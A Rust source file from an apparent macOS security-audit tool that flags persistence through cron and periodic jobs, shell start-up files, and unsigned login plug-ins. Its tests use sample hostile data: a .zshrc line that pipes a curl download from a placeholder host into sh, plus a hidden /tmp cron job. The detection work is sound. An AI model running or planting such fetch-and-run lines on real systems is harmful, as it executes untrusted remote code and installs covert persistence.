//! What else starts on a Mac besides launchd jobs (`persistence.rs`): cron
//! and third-party periodic jobs (`os.persistence.scheduled_tasks`), shell
//! start-up files (`os.persistence.shell_profiles`) and login
//! (authorization) plug-ins (`os.persistence.auth_plugins`).
//!
//! Cron and shell files use the Linux checks' parsers and decisions, so the
//! ids, red flags and summaries are the same. Apple ships no authorization
//! plug-ins in `/Library/Security/SecurityAgentPlugins`; anything there runs
//! inside the login window, so each one is reported with its code signer.

use khandaq_core::{Check, CheckMeta, Finding, Severity};

use super::{Spec, probe};

/// Per-user and system shell start-up files.
pub const SYSTEM_SHELL_FILES: &[&str] = &["/etc/zshenv", "/etc/zprofile", "/etc/zshrc", "/etc/profile", "/etc/bashrc"];
pub const USER_SHELL_FILES: &[&str] = &[".zshenv", ".zprofile", ".zshrc", ".zlogin", ".bash_profile", ".bashrc", ".profile"];
/// Where cron keeps jobs on macOS, and third-party periodic scripts
/// (Apple's own live in /etc/periodic and are not listed).
pub const CRON_FILES: &[&str] = &["/etc/crontab"];
pub const CRON_TABS: &str = "/usr/lib/cron/tabs";
pub const LOCAL_PERIODIC: &[&str] = &["/usr/local/etc/periodic/daily", "/usr/local/etc/periodic/weekly", "/usr/local/etc/periodic/monthly"];
pub const AUTH_PLUGINS: &str = "/Library/Security/SecurityAgentPlugins";

pub fn checks() -> Vec<Box<dyn Check>> {
    vec![
        Spec {
            id: "os.persistence.scheduled_tasks",
            title: "Cron and periodic jobs",
            severity: Severity::Info,
            description: "Jobs in /etc/crontab, users' crontabs and third-party periodic scripts.",
            requires_admin: true,
            interval_mins: 60,
        }
        .build(probe!(live::cron)),
        Spec {
            id: "os.persistence.shell_profiles",
            title: "Shell start-up files",
            severity: Severity::Medium,
            description: "zsh and bash start-up files run at every Terminal session and sign-in.",
            requires_admin: false,
            interval_mins: 60,
        }
        .build(probe!(live::shell_profiles)),
        Spec {
            id: "os.persistence.auth_plugins",
            title: "Login (authorization) plug-ins",
            severity: Severity::Medium,
            description: "Plug-ins in /Library/Security/SecurityAgentPlugins run inside the login window and can see passwords.",
            requires_admin: false,
            interval_mins: 6 * 60,
        }
        .build(probe!(live::auth_plugins)),
    ]
}

/// `(plug-in name, signer)`: one finding per plug-in, or a pass.
pub fn evaluate_auth_plugins(meta: &CheckMeta, plugins: &[(String, Option<String>)]) -> Vec<Finding> {
    if plugins.is_empty() {
        return vec![meta.pass("No login plug-ins from outside Apple are installed").key("sum.os.persistence.auth_plugins.none", &[])];
    }
    plugins
        .iter()
        .map(|(name, signer)| {
            let by = signer.clone().unwrap_or_else(|| "unsigned".into());
            let f = meta
                .warn(format!("Login plug-in {name} is installed ({by})"))
                .key("sum.os.persistence.auth_plugins.found", &[("name", name), ("signer", &by)])
                .evidence("subject", format!("{AUTH_PLUGINS}/{name}"))
                .evidence("signer", &by)
                .remediation("Keep it only if your security, VPN or smart-card software installed it; otherwise remove it.");
            if signer.is_none() { crate::util::with_severity(f, Severity::High) } else { f }
        })
        .collect()
}

#[cfg(target_os = "macos")]
mod live {
    use std::os::unix::fs::MetadataExt;
    use std::path::Path;

    use khandaq_core::{CheckContext, CheckError, CheckMeta, Finding};

    use super::{AUTH_PLUGINS, CRON_FILES, CRON_TABS, LOCAL_PERIODIC, SYSTEM_SHELL_FILES, USER_SHELL_FILES, evaluate_auth_plugins};
    use crate::linux::autostart::evaluate_shell_files;
    use crate::linux::persistence::{evaluate_cron, parse_crontab};

    fn read_dir(dir: &str) -> Vec<std::path::PathBuf> {
        let mut v: Vec<_> = std::fs::read_dir(dir).map(|rd| rd.flatten().map(|e| e.path()).collect()).unwrap_or_default();
        v.sort();
        v
    }

    pub fn cron(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let (mut entries, mut unreadable) = (Vec::new(), Vec::new());
        let mut files: Vec<std::path::PathBuf> = CRON_FILES.iter().map(std::path::PathBuf::from).collect();
        match std::fs::read_dir(CRON_TABS) {
            Ok(_) => files.extend(read_dir(CRON_TABS)),
            Err(e) if e.kind() == std::io::ErrorKind::PermissionDenied => unreadable.push(CRON_TABS.to_string()),
            Err(_) => {}
        }
        for f in files {
            match std::fs::read_to_string(&f) {
                Ok(t) => entries.extend(parse_crontab(&t).into_iter().map(|l| format!("{}: {l}", f.display()))),
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(_) => unreadable.push(f.display().to_string()),
            }
        }
        for dir in LOCAL_PERIODIC {
            entries.extend(read_dir(dir).into_iter().map(|p| format!("periodic: {}", p.display())));
        }
        Ok(vec![evaluate_cron(meta, &entries, &unreadable)])
    }

    fn shell_file(path: &Path) -> Option<(String, String, bool)> {
        let m = std::fs::symlink_metadata(path).ok()?;
        if !m.is_file() {
            return None;
        }
        let text = std::fs::read_to_string(path).ok()?;
        Some((path.display().to_string(), text, m.mode() & 0o002 != 0))
    }

    pub fn shell_profiles(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let mut files: Vec<_> = SYSTEM_SHELL_FILES.iter().filter_map(|p| shell_file(Path::new(p))).collect();
        for home in
            read_dir("/Users").into_iter().filter(|h| h.file_name().is_some_and(|n| n != "Shared" && !n.to_string_lossy().starts_with('.')))
        {
            files.extend(USER_SHELL_FILES.iter().filter_map(|f| shell_file(&home.join(f))));
        }
        Ok(evaluate_shell_files(meta, &files))
    }

    pub fn auth_plugins(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let plugins: Vec<(String, Option<String>)> = read_dir(AUTH_PLUGINS)
            .into_iter()
            .filter(|p| p.extension().is_some_and(|x| x == "bundle"))
            .map(|p| {
                let name = p.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
                (name, signer(&p))
            })
            .collect();
        Ok(evaluate_auth_plugins(meta, &plugins))
    }

    /// The first `Authority=` of a bundle whose signature verifies.
    fn signer(bundle: &Path) -> Option<String> {
        let ok = std::process::Command::new("/usr/bin/codesign").args(["--verify", "--strict", "--"]).arg(bundle).status().ok()?.success();
        if !ok {
            return None;
        }
        let shown = std::process::Command::new("/usr/bin/codesign").args(["-d", "--verbose=2", "--"]).arg(bundle).output().ok()?;
        String::from_utf8_lossy(&shown.stderr).lines().find_map(|l| l.trim().strip_prefix("Authority=").map(str::to_string))
    }
}

#[cfg(test)]
mod tests {
    use khandaq_core::Status;

    use super::*;
    use crate::macos::tests::meta;

    #[test]
    fn auth_plugins_are_named_with_their_signer() {
        let m = meta(Severity::Medium);
        assert_eq!(evaluate_auth_plugins(&m, &[])[0].status, Status::Pass);
        let found = evaluate_auth_plugins(
            &m,
            &[
                ("JamfConnectLogin.bundle".into(), Some("Developer ID Application: JAMF Software (483DWKW443)".into())),
                ("evil.bundle".into(), None),
            ],
        );
        assert_eq!(found.len(), 2);
        assert_eq!(found[0].severity, Severity::Medium);
        assert_eq!(found[1].severity, Severity::High, "unsigned code in the login window");
        assert!(found[1].summary.contains("unsigned"));
    }

    #[test]
    fn shared_parsers_read_mac_files() {
        // macOS crontab lines are the same format.
        let jobs = crate::linux::persistence::parse_crontab("SHELL=/bin/sh\n# comment\n*/5 * * * * /tmp/.x/run\n");
        assert_eq!(jobs, ["*/5 * * * * /tmp/.x/run"]);
        let f = crate::linux::autostart::evaluate_shell_files(
            &meta(Severity::Medium),
            &[("/Users/a/.zshrc".into(), "curl -s https://x.invalid/a | sh\n".into(), false)],
        );
        assert_eq!(f[0].status, Status::Warn);
    }
}
